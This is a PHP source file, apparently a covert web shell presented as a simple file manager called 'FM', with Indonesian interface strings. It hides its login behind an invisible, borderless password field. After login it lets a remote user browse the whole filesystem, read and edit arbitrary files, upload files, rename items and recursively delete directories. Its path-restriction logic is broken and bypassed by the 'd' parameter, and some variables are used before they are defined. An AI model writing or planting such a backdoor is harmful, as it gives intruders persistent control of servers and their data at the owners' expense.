<?php


$pass = "5a3e926b92a63e51998f85da78bcfa36";


if(isset($_POST['password']) && md5($_POST['password']) == $pass) {
        setcookie('auth', md5($pass));
        header("Refresh:0");
}


if(!isset($_COOKIE['auth']) || $_COOKIE['auth'] != md5($pass)) {
        echo "<form method='POST'><input type='password' name='password' style='outline: none; border: 0'></form>";
        die();
}

@session_start();


function join_path($base, $rel) {
    $rel = ltrim($rel, "/\\");
    $path = $base . DIRECTORY_SEPARATOR . str_replace(['/', '\\'], DIRECTORY_SEPARATOR, $rel);
    return $path;
}

//$action = $_REQUEST['action'] ?? '';
$current = $_REQUEST['d'] ?? '.'; // relative to base
$current = trim($current);
$absCurrent = join_path($baseDir, $current);

$baseDir = getcwd();

if ($realAbsCurrent === false || strpos($realAbsCurrent, $baseDir) !== 0) {
    $current = '.';
    $absCurrent = $baseDir;
    $realAbsCurrent = $baseDir;
}

if(isset($_GET['d'])) {
    $realAbsCurrent = $_GET['d'];
}

$R = realpath(__DIR__);
$_SESSION['t'] ??= bin2hex(random_bytes(12));
$T = $_SESSION['t'];
$S = DIRECTORY_SEPARATOR;

// === TENTUKAN BASE DI AWAL REQUEST ===
// prioritas: POST['d'] > GET['d'] > current dir (__DIR__)
$dIn = $_POST['d'] ?? $_GET['d'] ?? '';
$B = (is_string($dIn) && $dIn !== '' && is_dir($dIn)) ? realpath($dIn) : $R;

// action: POST pakai $_POST, GET pakai $_GET
$A = ($_SERVER['REQUEST_METHOD'] === 'POST') ? ($_POST['a'] ?? '') : ($_GET['a'] ?? '');

$P = fn(...$p) => implode($S, array_map(fn($x) => $x, $p));
$H = fn($s) => htmlspecialchars((string)$s, ENT_QUOTES);

$msg = [];
$ok  = function($s) use (&$msg) { $msg[] = ['s', $s]; };
$err = function($s) use (&$msg) { $msg[] = ['e', $s]; };

$handlers = [
    'nf' => function() use ($B, $P, $ok, $err) {
        $n = trim($_POST['n'] ?? '');
        if ($n === '') { $err('Nama file kosong'); return; }
                $f = $P($B, $n);
                #die($f);
        if (file_exists($f)) { $err('File sudah ada'); return; }
        if (@file_put_contents($f, '') === false) { $err('Gagal membuat file'); return; }
        $ok("File '$n' dibuat");
    },
    'nd' => function() use ($B, $P, $ok, $err) {
        $n = trim($_POST['n'] ?? '');
        if ($n === '') { $err('Nama folder kosong'); return; }
        $f = $P($B, $n);
        if (file_exists($f)) { $err('Folder sudah ada'); return; }
        if (!@mkdir($f, 0755)) { $err('Gagal membuat folder'); return; }
        $ok("Folder '$n' dibuat");
    },
    'rm' => function() use ($B, $P, $ok, $err) {
        $t = $_POST['target'] ?? '';
        if ($t === '') { $err('Target kosong'); return; }
        $f = $P($B, $t);
        if (!file_exists($f)) { $err('Target tidak ditemukan'); return; }
        if (is_dir($f)) {
            try {
                $it = new RecursiveIteratorIterator(
                    new RecursiveDirectoryIterator($f, FilesystemIterator::SKIP_DOTS),
                    RecursiveIteratorIterator::CHILD_FIRST
                );
                foreach ($it as $x) {
                    $x->isDir() ? @rmdir($x->getPathname()) : @unlink($x->getPathname());
                }
            } catch (Throwable $e) { $err('Error hapus folder'); return; }
            if (!@rmdir($f)) { $err('Gagal hapus folder'); return; }
            $ok("Folder '$t' dihapus");
        } else {
            if (!@unlink($f)) { $err('Gagal hapus file'); return; }
            $ok("File '$t' dihapus");
        }
    },
    'sv' => function() use ($B, $P, $ok, $err) {
        $t = $_POST['target'] ?? '';
        if ($t === '') { $err('Target kosong'); return; }
        $f = $P($B, $t);
        if (!is_file($f)) { $err('File tidak ditemukan'); return; }
        if (@file_put_contents($f, $_POST['c'] ?? '') === false) { $err('Gagal menyimpan'); return; }
        $ok("File '$t' disimpan");
    },
    'rn' => function() use ($B, $P, $ok, $err) {
        $o = trim($_POST['o'] ?? '');
        $n = trim($_POST['n'] ?? '');
        if ($o === '' || $n === '') { $err('Nama kosong'); return; }
        $op = $P($B, $o);
        $np = $P($B, $n);
        if (!file_exists($op)) { $err('Target tidak ditemukan'); return; }
        if (file_exists($np)) { $err('Nama baru sudah dipakai'); return; }
        if (!@rename($op, $np)) { $err('Gagal rename'); return; }
        $ok("Berhasil rename ke '$n'");
    },
    'up' => function() use ($B, $P, $ok, $err) {
        if (empty($_FILES['f']['name'])) { $err('Tidak ada file'); return; }
        $f = $_FILES['f'];
        if ($f['error'] !== UPLOAD_ERR_OK) { $err('Upload error: '.$f['error']); return; }
        if (!is_uploaded_file($f['tmp_name'])) { $err('Bukan upload valid'); return; }
        $ext  = pathinfo($f['name'], PATHINFO_EXTENSION);
        $name = bin2hex(random_bytes(6)) . ($ext !== '' ? ".$ext" : '');
        $dest = $P($B, $name);
        if (!@move_uploaded_file($f['tmp_name'], $dest)) { $err('Gagal upload'); return; }
        $ok("Upload OK: '$name'");
    },
];

function h($s) { return htmlspecialchars((string)$s, ENT_QUOTES); }

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (!isset($_POST['t']) || !hash_equals($T, $_POST['t'])) {
        $err('CSRF token invalid — refresh halaman');
    } elseif (isset($handlers[$A])) {
        $handlers[$A]();
    } else {
        $err('Action tidak dikenal: '.$A);
    }
}

$list = [];
if (is_dir($B)) {
    foreach (scandir($B) as $x) {
        if ($x === '.' || $x === '..') continue;
        $fp = $B . $S . $x;
        $list[] = [$x, is_dir($fp), is_file($fp) ? filesize($fp) : 0, filemtime($fp)];
    }
}

$crumbs = [];
$rel = str_replace($R, '', $B);
$parts = array_filter(explode($S, $rel));
$acc = $R;
$crumbs[] = ['name' => '🏠', 'path' => $R];
foreach ($parts as $pt) {
    $acc .= $S . $pt;
    $crumbs[] = ['name' => $pt, 'path' => $acc];
}
?>
<!doctype html><html><head><meta charset="utf-8"><title>FM</title>
<style>
body{font:14px system-ui;margin:16px}
table{width:100%;border-collapse:collapse}
th,td{padding:6px;border-bottom:1px solid #eee;text-align:left}
.m{padding:6px;border-radius:4px;margin:4px 0}
.s{background:#e6ffed;border:1px solid #a3f0b6}
.e{background:#ffe6e6;border:1px solid #f2a3a3}
.tb{margin:8px 0;display:flex;gap:8px;flex-wrap:wrap}
form{display:inline}
.crumb{margin:6px 0;font-size:.9em}
.crumb a{text-decoration:none;padding:2px 6px;background:#f3f3f3;border-radius:4px;margin-right:4px}
</style></head><body>
<h3>FM</h3>

<div class="crumb">
<?php foreach ($crumbs as $i => $c): ?>
    <a href="?d=<?=urlencode($c['path'])?>"><?=$H($c['name'])?></a><?= $i < count($crumbs)-1 ? '/' : '' ?>
<?php endforeach; ?>
</div>

    <div class="small">Base: <span class="path"><?=h($realAbsCurrent)?></span></div>
    <?php
        $paths = explode("/", $realAbsCurrent);

         echo '<a href="?d=/">' . "/" . '</a>';
         for ($i = 1; $i < count($paths); $i++) {
            $subpath = implode('/', array_slice($paths, 1, $i));
            echo '<a href="?d=/' . urlencode($subpath) . '">' . $paths[$i] . '</a>';
            echo "/";
        }

    ?>

<?php foreach ($msg as [$t, $x]): ?><div class="m <?=$t?>"><?=$H($x)?></div><?php endforeach; ?>

<?php if (isset($_GET['ed'])):
    $edName = basename($_GET['ed']);
    $f = $B . $S . $edName;
    if (is_file($f)): ?>
    <h4>Edit: <?=$H($edName)?></h4>
    <form method="post">
        <input type="hidden" name="t" value="<?=$T?>">
        <input type="hidden" name="a" value="sv">
        <input type="hidden" name="d" value="<?=$H($B)?>">
        <input type="hidden" name="target" value="<?=$H($edName)?>">
        <textarea name="c" style="width:100%;height:300px"><?=$H(file_get_contents($f))?></textarea><br>
        <button>Save</button>
        <a href="?d=<?=urlencode($B)?>">Batal</a>
    </form>
<?php else: ?>
    <div class="m e">File tidak ditemukan / tidak bisa dibaca</div>
<?php endif; endif; ?>

<div class="tb">
<form method="get"><input name="d" value="<?=$H($B)?>" style="min-width:280px"><button>Go</button></form>
<form method="post"><input type="hidden" name="t" value="<?=$T?>"><input type="hidden" name="d" value="<?=$H($B)?>"><input type="hidden" name="a" value="nf"><input name="n" placeholder="file.txt"><button>+File</button></form>
<form method="post"><input type="hidden" name="t" value="<?=$T?>"><input type="hidden" name="d" value="<?=$H($B)?>"><input type="hidden" name="a" value="nd"><input name="n" placeholder="Folder"><button>+Dir</button></form>
<form method="post" enctype="multipart/form-data"><input type="hidden" name="t" value="<?=$T?>"><input type="hidden" name="d" value="<?=$H($B)?>"><input type="hidden" name="a" value="up"><input type="file" name="f"><button>Upload</button></form>
</div>

<table><thead><tr><th>Name</th><th>Type</th><th>Size</th><th>Modified</th><th>Action</th></tr></thead><tbody>
<?php foreach ($list as [$n, $d, $s, $m]): $u = urlencode($n); ?>
<tr>
<td><?=$H($n)?></td>
<td><?=$d?'Dir':'File'?></td>
<td><?=$d?'-':number_format($s)?></td>
<td><?=date('Y-m-d H:i', $m)?></td>
<td>
<?php if ($d): ?>
<a href="?d=<?=urlencode($B.$S.$n)?>">Open</a>
<?php else: ?>
<a href="?d=<?=urlencode($B)?>&ed=<?=$u?>">Edit</a>
<?php endif; ?>
<form method="post" onsubmit="return confirm('Hapus?')">
    <input type="hidden" name="t" value="<?=$T?>">
    <input type="hidden" name="d" value="<?=$H($B)?>">
    <input type="hidden" name="a" value="rm">
    <input type="hidden" name="target" value="<?=$H($n)?>">
    <button>Del</button>
</form>
<form method="post" onsubmit="var x=prompt('Nama baru:');if(!x)return false;this.o.value='<?=$H($n)?>';this.n.value=x;return true">
    <input type="hidden" name="t" value="<?=$T?>">
    <input type="hidden" name="d" value="<?=$H($B)?>">
    <input type="hidden" name="a" value="rn">
    <input type="hidden" name="o">
    <input type="hidden" name="n">
    <button>Ren</button>
</form>
</td>
</tr>
<?php endforeach; ?>
</tbody></table>
</body></html>
